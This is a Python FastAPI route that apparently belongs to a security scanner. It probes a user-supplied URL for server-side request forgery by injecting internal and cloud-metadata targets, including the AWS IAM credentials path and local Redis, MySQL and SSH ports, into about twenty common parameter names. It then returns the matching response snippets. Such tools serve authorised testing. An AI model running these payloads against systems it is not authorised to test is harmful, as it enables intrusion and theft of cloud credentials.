from fastapi import APIRouter
from pydantic import BaseModel
import requests
import uuid

requests.packages.urllib3.disable_warnings()

router = APIRouter(tags=["SSRF"])

SSRF_TARGETS = [
    ("http://127.0.0.1", ["localhost", "127"]),
    ("http://localhost", ["localhost"]),
    ("http://169.254.169.254/latest/meta-data/", ["ami-id", "instance-id", "iam"]),
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", ["AccessKeyId"]),
    ("http://metadata.google.internal/computeMetadata/v1/", ["google"]),
    ("http://169.254.169.254/metadata/v1/", ["digitalocean", "droplet"]),
    ("http://0.0.0.0", ["localhost", "root"]),
    ("http://[::1]", ["localhost"]),
    ("http://127.0.0.1:22", ["SSH", "OpenSSH"]),
    ("http://127.0.0.1:6379", ["redis", "REDIS"]),
    ("http://127.0.0.1:3306", ["mysql", "MySQL"]),
]

SSRF_PARAMS = [
    "url", "uri", "path", "src", "source", "dest", "destination",
    "redirect", "proxy", "fetch", "load", "link", "href", "data", "image",
    "img", "file", "document", "resource", "endpoint", "callback",
]


class SSRFRequest(BaseModel):
    url: str


@router.post("/ssrf")
def ssrf_check(req: SSRFRequest):
    scan_id = str(uuid.uuid4())
    findings = []

    for param in SSRF_PARAMS:
        for target_url, indicators in SSRF_TARGETS:
            test_url = f"{req.url}?{param}={target_url}"
            try:
                r = requests.get(test_url, timeout=5, verify=False, allow_redirects=False)
                body_lower = r.text[:800].lower()
                hit_indicator = next((i for i in indicators if i.lower() in body_lower), None)
                if hit_indicator or r.status_code == 200:
                    if hit_indicator:
                        findings.append({
                            "parameter": param,
                            "ssrf_target": target_url,
                            "indicator_found": hit_indicator,
                            "response_snippet": r.text[:300],
                            "status_code": r.status_code,
                            "severity": "Critical",
                        })
            except Exception:
                pass

    return {
        "scan_id": scan_id,
        "url": req.url,
        "vulnerable": len(findings) > 0,
        "findings": findings,
        "note": "Confirmed SSRF when indicator keywords appear in response. "
                "Blind SSRF requires an out-of-band callback (use Burp Collaborator or interactsh).",
    }
